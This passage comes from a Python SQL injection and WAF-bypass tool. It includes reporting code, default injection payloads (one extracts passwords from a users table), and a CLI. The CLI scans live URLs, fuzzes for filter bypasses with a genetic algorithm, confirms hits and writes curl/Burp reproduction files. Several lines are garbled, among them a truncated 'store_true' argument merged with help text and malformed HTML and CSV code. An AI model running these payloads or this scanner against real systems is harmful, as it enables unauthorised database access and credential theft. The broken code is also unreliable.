            line += f' http={fr.http.status} t={fr.http.elapsed_ms:>5.0f}ms len={fr.http.length}'
            if fr.http.error_signatures:
                line += f' err={len(fr.http.error_signatures)}'
        if fr.confirmation:
            line += f' conf={fr.confirmation.note[:30]}'
        print(line)


# ============================================================
# 18. Reporter
# ============================================================
class Reporter:
    @staticmethod
    def summary(results: List[FinalResult]):
        n = len(results)
        if not n: print('no results.'); return
        confirmed = sum(1 for r in results if r.confirmation and r.confirmation.confirmed)
        local_bp = sum(1 for r in results if r.local.is_bypass)
        http_bp = sum(1 for r in results if r.http and r.http.suspected_bypass)
        blocked = sum(1 for r in results if r.local.waf_blocked)
        bool_inj = sum(1 for r in results if r.boolean_probe and r.boolean_probe.injectable)
        print(f'\n{C.CYAN}{"="*72}{C.RESET}')
        print(f'{C.BOLD}Summary{C.RESET}  total={n}  '
              f'{C.RED}confirmed={confirmed}{C.RESET}  '
              f'{C.YELLOW}http-suspect={http_bp}{C.RESET}  '
              f'{C.MAGENTA}local-bypass={local_bp}{C.RESET}  '
              f'{C.GREEN}blocked={blocked}{C.RESET}  '
              f'bool-inj={bool_inj}')
        print(f'{C.CYAN}{"="*72}{C.RESET}')

    @staticmethod
    def to_json(results: List[FinalResult], path: str):
        with open(path, 'w', encoding='utf-8') as f:
            json.dump([r.to_dict() for r in results], f, ensure_ascii=False, indent=2,
                      default=str)
        log.info('JSON written: %s', path)

    @staticmethod
    def to_csv(results: List[FinalResult], path: str):
        with open(path, 'w', encoding='utf-8', newline='') as f:
            w = csv.writer(f)
            w.writerow(['point', 'label', 'confirmed', 'local_bypass', 'http_bypass',
                        'waf_blocked', 'waf_hits', 'ast_score', 'ast_class',
                        'http_status', 'http_time_ms', 'http_len',
                        'http_err', 'conf_note', 'payload'])
            for r in results:
                w.writerow([
                    r.point, r.label,
                    bool(r.confirmation and r.confirmation.confirmed),
                    r.local.is_bypass,
                    bool(r.http and r.http.suspected_bypass),
                    r.local.waf_blocked, '|'.join(r.local.waf_hits),
                    r.local.ast.threat_score, r.local.ast.classification,
                    r.http.status if r.http else '',
                    f'{r.http.elapsed_ms:.0f}' if r.http else   r.http.length if r.http else '',
                    len(r.http.error_signatures) if r.http else '',
                    r.confirmation.note if r.confirmation else '',
                    r.payload,
                ])
        log.info('CSV written: %s', path)

    @staticmethod
    def to_html(results: List[FinalResult], path: str):
        rows = []
        for r in results:
            if r.confirmation and r.confirmation.confirmed: css = 'confirmed'
            elif r.http and r.http.suspected_bypass: css = 'suspect'
            elif r.local.is_bypass: css = 'local'
            elif r.local.waf_blocked: css = 'blocked'
            else: css = 'other'
            payload = html_lib.escape(r.payload[:200])
            http_cell = ''
            if r.http and r.http.status != -1:
                http_cell = (f'{r.http.status} / {r.http.elapsed_ms:.0f}ms / '
                             f'{r.http.length}B / errs={len(r.http.error_signatures)}')
            conf_cell = ''
            if r.confirmation:
                conf_cell = f'{"✓" if r.confirmation.confirmed else "✗"} {r.confirmation.note}'
            rows.append(
                f'<tr class="{css}"><td>{html_lib.escape(r.point)}</td>'
                f'<td>{html_lib.escape(r.label)}</td>'
                f'<td>{r.local.ast.classification}</td>'
                f'<td>{r.local.ast.threat_score}</td>'
                f'<td>{r.local.waf_blocked}</td>'
                f'<td>{",".join(r.local.waf_hits)}<<td>{http_cell}</td>'
                f'<td>{html_lib.escape(conf_cell)}</td>'
                f'<td><code>{payload}</code></td></tr>')
        confirmed = sum(1 for r in results if r.confirmation and r.confirmation.confirmed)
        html = f"""<!doctype html><html><head><meta charset="utf-8">
<title>SQLi WAF Bypass Report</title>
<style>
body {{ font-family: -apple-system, sans-serif; margin: 2em; }}
h1 {{ margin-bottom: .5em; }}
.stats {{ background: #f0f0f0; padding: 1em; border-radius: 4px; }}
table {{ border-collapse: collapse; width: 100%; font-size: 13px; margin-top: 1em;}}
th, td {{ border: 1px solid #ddd; padding: 6px 8px; text-align: left; vertical-align: top; }}
th {{ background: #444; color: white; }}
tr.confirmed {{ background: #ffb3b3; font-weight: 600; }}
tr.suspect {{ background: #ffe5b3; }}
tr.local {{ background: #ffe5e5; }}
tr.blocked {{ background: #d4edda; }}
tr.other {{ background: #fffde7; }}
code {{ font-size: 12px; word-break: break-all; }}
</style></head><body>
<h1>SQLi WAF Bypass Report</h1>
<div class="stats">Total: {len(results)}  |  <b>Confirmed: {confirmed}</b></div>
<table><thead><tr><th>Point</th><th>Label</th><th>AST Class</th>
<th>AST Score</th><th>Blocked</th><th>WAF Hits</th><th>HTTP</th>
<th>Confirm</th><th>Payload</th></tr></thead>
<tbody>{''.join(rows)}</tbody></table></body></html>"""
        with open(path, 'w', encoding='utf-8') as f: f.write(html)
        log.info('HTML written: %s', path)


# ============================================================
# 19. Default Payloads & CLI
# ============================================================
DEFAULT_PAYLOADS = [
    "1 UNION SELECT user(),version()",
    "1' OR 1=1-- ",
    "1 AND SLEEP(2)",
    "1' AND (SELECT EXTRACTVALUE(1,CONCAT(0x7e,user())))-- ",
    "1; SELECT pg_sleep(2)-- ",
    "admin' UNION SELECT password FROM users WHERE '1'='1",
]


def parse_headers_arg(s: str) -> Dict[str, str]:
    out = {}
    for kv in s.split(';'):
        if ':' in kv:
            k, v = kv.split(':', 1); out[k.strip()] = v.strip()
    return out


def build_request_from_args(args) -> HTTPRequest:
    if args.r:
        req = RawRequestParser.from_file(args.r, force_ssl=args.force_ssl)
        if args.cookie:
            req.headers['Cookie'] = args.cookie
            req.cookies = {kv.split('=', 1)[0].strip(): kv.split('=', 1)[1].strip()
                           for kv in args.cookie.split(';') if '=' in kv}
        if args.headers: req.headers.update(parse_headers_arg(args.headers))
        if args.user_agent: req.headers['User-Agent'] = args.user_agent
        if args.data is not None:
            req.body = args.data; req.method = args.method or 'POST'
        return req

    if not args.url: raise SystemExit('需要 -u/--url 或 -r')
    method = (args.method or ('POST' if args.data else 'GET')).upper()
    parsed = urllib.parse.urlparse(args.url)
    headers = {'Host': parsed.netloc,
               'User-Agent': args.user_agent or USER_AGENTS[0],
               'Accept': '*/*'}
    if args.headers: headers.update(parse_headers_arg(args.headers))
    cookies = {}
    if args.cookie:
        headers['Cookie'] = args.cookie
        for kv in args.cookie.split(';'):
            if '=' in kv:
                k, v = kv.split('=', 1); cookies[k.strip()] = v.strip()
    body = args.data or ''
    if body and 'Content-Type' not in headers:
        headers['Content-Type'] = 'application/x-www-form-urlencoded'
    path_qs = parsed.path or '/'
    if parsed.query: path_qs += '?' + parsed.query
    port = parsed.port or (443 if parsed.scheme == 'https' else 80)
    return HTTPRequest(method=method, url=args.url, scheme=parsed.scheme,
                       host=parsed.hostname or '', port=port, path=path_qs,
                       headers=headers, cookies=cookies, body=body)


def cmd_scan(args):
    req = build_request_from_args(args)
    log.info(f'[*] target: {req.method} {req.url}')

    detector = InjectionPointDetector(
        level=args.level,
        only=[args.p] if args.p else None,
        skip=args.skip.split(',') if args.skip else None)

    waf = get_waf(args.waf)
    evaluator = Evaluator(waf, ASTAnalyzer(use_normalize=not args.no_normalize),
                          bypass_threshold=args.threshold)
    generator = PayloadGenerator()

    http_engine = None
    if not args.local_only:
        http_engine = HTTPEngine(
            proxy=args.proxy, timeout=args.timeout,
            verify_ssl=not args.no_verify, rate_limit=args.rate_limit,
            random_agent=args.random_agent, threads=args.threads)

    engine = ScanEngine(
        request=req, evaluator=evaluator, generator=generator,
        detector=detector, http_engine=http_engine,
        send_blocked=args.send_blocked, threads=args.threads,
        enable_confirm=not args.no_confirm and (http_engine is not None),
        confirm_repeats=args.confirm_repeats,
        enable_boolean=not args.no_boolean and (http_engine is not None),
        use_context_payloads=not args.no_context,
        artifact_dir=args.artifacts)

    base = ([args.payload] if args.payload else
            (open(args.payload_file).read().splitlines() if args.payload_file else None))
    tamper = args.tamper.split(',') if args.tamper else None

    results = engine.run(base, tamper=tamper)

    Reporter.summary(results)
    if args.output_dir:
        os.makedirs(args.output_dir, exist_ok=True)
        Reporter.to_json(results, os.path.join(args.output_dir, 'report.json'))
        Reporter.to_csv(results, os.path.join(args.output_dir, 'report.csv'))
        Reporter.to_html(results, os.path.join(args.output_dir, 'report.html'))


def cmd_fuzz(args):
    req = build_request_from_args(args)
    detector = InjectionPointDetector(
        level=args.level, only=[args.p] if args.p else None)
    points = detector.detect(req)
    if not points: log.error('no injection points'); return
    point = points[0]
    log.info(f'[*] fuzzing point: {point}')

    waf = get_waf(args.waf)
    evaluator = Evaluator(waf, ASTAnalyzer(use_normalize=not args.no_normalize),
                          bypass_threshold=args.threshold)

    base = args.payload
    if not base and point.context:
        base = build_context_payloads(point.context)[0]
    base = base or DEFAULT_PAYLOADS[0]

    fuzzer = GeneticFuzzer(base_payload=base, evaluator=evaluator,
                           population=args.population, generations=args.generations,
                           max_depth=args.depth)
    bypasses, _ = fuzzer.run()
    log.info(f'\n[*] {len(bypasses)} unique local bypasses found')

    final: List[FinalResult] = []
    http_engine = None
    if not args.local_only and bypasses:
        http_engine = HTTPEngine(
            proxy=args.proxy, timeout=args.timeout,
            verify_ssl=not args.no_verify, rate_limit=args.rate_limit,
            random_agent=args.random_agent, threads=args.threads)
        http_engine.calibrate(req)
        http_engine.timing.calibrate(lambda: http_engine.send(req)[1])

    confirmer = (Confirmer(http_engine, repeats=args.confirm_repeats)
                 if (http_engine and not args.no_confirm) else None)

    bypass_idx = 0
    for b in bypasses:
        hr = None; conf = None
        if http_engine:
            mutated = RequestMutator.apply(req, point, b.payload)
            hr = http_engine.probe(mutated, b.payload)
            if confirmer and (hr.suspected_bypass or b.is_bypass):
                expected = looks_like_time_based(b.payload) or 0
                conf = confirmer.confirm(req, point, b.payload,
                                         expected_delay_ms=expected)
        fr = FinalResult(point=str(point), label=b.label, payload=b.payload,
                         local=b, http=hr, confirmation=conf)
        final.append(fr)
        ScanEngine._print_one(fr)
        if args.artifacts and conf and conf.confirmed:
            bypass_idx += 1
            mutated = RequestMutator.apply(req, point, b.payload)
            ArtifactGenerator.write_all(args.artifacts, bypass_idx, mutated,
                                        b.label, b.payload)

    Reporter.summary(final)
    if args.output_dir:
        os.makedirs(args.output_dir, exist_ok=True)
        Reporter.to_json(final, os.path.join(args.output_dir, 'fuzz_report.json'))
        Reporter.to_html(final, os.path.join(args.output_dir, 'fuzz_report.html'))


def cmd_list(args):
    print(f'{C.BOLD}WAF profiles:{C.RESET}')
    for n in WAF_REGISTRY: print(f'  - {n}')
    print(f'\n{C.BOLD}Mutators:{C.RESET}')
    for n in Mutators.all(): print(f'  - {n}')
    print(f'\n{C.BOLD}Encoders:{C.RESET}')
    for n in Encoders.all(): print(f'  - {n}')
    print(f'\n{C.BOLD}Context payload templates:{C.RESET}')
    for k, v in CONTEXT_PAYLOADS.items():
        print(f'  - {k}: {len(v)} templates')


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        prog='sqli_bypass_lab',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description='SQL Injection WAF Bypass Lab — sqlmap-style + P0/P1 upgrades',
        epilog="""
Examples:
  # 直连 URL + 上下文 payload + 三次确认 + 产物
  %(prog)s scan -u 'https://t.test/api?id=1' -p id --artifacts ./artifacts

  # 读取 raw 请求, 用 * 标记注入点, 启用所有升级
  %(prog)s scan -r req.txt --waf token --artifacts ./out --output-dir ./report

  # POST + 自定义 tamper
  %(prog)s scan -u 'https://t.test/login' --data 'u=admin&p=*' \\
      --tamper random_case,inline_comment,hex_literal

  # 仅本地, 关闭确认 (快速预演)
  %(prog)s scan -r req.txt --local-only --no-confirm --no-boolean

  # 遗传算法 fuzz
  %(prog)s fuzz -r req.txt --population 40 --generations 30 \\
      --proxy http://127.0.0.1:8080 --artifacts ./fuzz_artifacts

  # 列出可用模块
  %(prog)s list
""")
    sub = p.add_subparsers(dest='cmd', required=True)

    def add_common(sp):
        g = sp.add_argument_group('target')
        g.add_argument('-u', '--url')
        g.add_argument('-r', help='Raw HTTP request file')
        g.add_argument('--method'); g.add_argument('--data')
        g.add_argument('--cookie'); g.add_argument('--headers')
        g.add_argument('--user-agent'); g.add_argument('--force-ssl', action='store_true')

        g = sp.add_argument_group('injection')
        g.add_argument('-p', help='指定参数 (raw 中可用 * 标记)')
        g.add_argument('--skip', help='跳过参数 (逗号分隔)')
        g.add_argument('--level', type=int, default=1, choices=[1, 2, 3])

        g = sp.add_argument_group('payload')
        g.add_argument('--payload'); g.add_argument('--payload-file')
        g.add_argument('--tamper', help='变异链路 (逗号分隔)')
        g.add_argument('--no-context', action='store_true',
                       help='禁用上下文 payload (P1-3)')

        g = sp.add_argument_group('waf / ast')
        g.add_argument('--waf', default='strict', choices=list(WAF_REGISTRY))
        g.add_argument('--threshold', type=int, default=30)
        g.add_argument('--no-normalize', action='store_tru用 AST 规范化 (P1-2)')

        g = sp.add_argument_group('http')
        g.add_argument('--proxy'); g.add_argument('--timeout', type=float, default=15.0)
        g.add_argument('--no-verify', action='store_true')
        g.add_argument('--rate-limit', type=float, default=0.0)
        g.add_argument('--random-agent', action='store_true')
        g.add_argument('--threads', type=int, default=1)
        g.add_argument('--send-blocked', action='store_true')
        g.add_argument('--local-only', action='store_true')

        g = sp.add_argument_group('confirmation (P0-12)')
        g.add_argument('--no-confirm', action='store_true', help='关闭误报压制')
        g.add_argument('--confirm-repeats', type=int, default=3)

        g = sp.add_argument_group('boolean blind (P1-6)')
        g.add_argument('--no-boolean', action='store_true', help='关闭布尔盲注探测')

        g = sp.add_argument_group('output')
        g.add_argument('--output-dir', help='报告目录')
        g.add_argument('--artifacts', help='产物目录 (P0-10): curl/burp/python')
        g.add_argument('--batch', action='store_true')
        g.add_argument('-v', '--verbose', action='store_true')

    s = sub.add_parser('scan', help='扫描 + 全维度变异 + 远程探测 + 确认')
    add_common(s); s.set_defaults(func=cmd_scan)

    s = sub.add_parser('fuzz', help='遗传算法发掘绕过')
    add_common(s)
    s.add_argument('--population', type=int, default=30)
    s.add_argument('--generations', type=int, default=25)
    s.add_argument('--depth', type=int, default=4)
    s.set_defaults(func=cmd_fuzz)

    s = sub.add_parser('list', help='列出可用模块')
    s.set_defaults(func=cmd_list)
    return p


def main():
    if not HAS_SQLGLOT:
        print('请安装 sqlglot: pip install sqlglot', file=sys.stderr); sys.exit(1)
    banner()
    args = build_parser().parse_args()
    if getattr(args, 'verbose', False):
        logging.getLogger().setLevel(logging.DEBUG)
    args.func(args)


if __name__ == '__main__':
    try: main()
    except KeyboardInterrupt:
        print(f'\n{C.YELLOW}[!] interrupted{C.RESET}'); sys.exit(130)
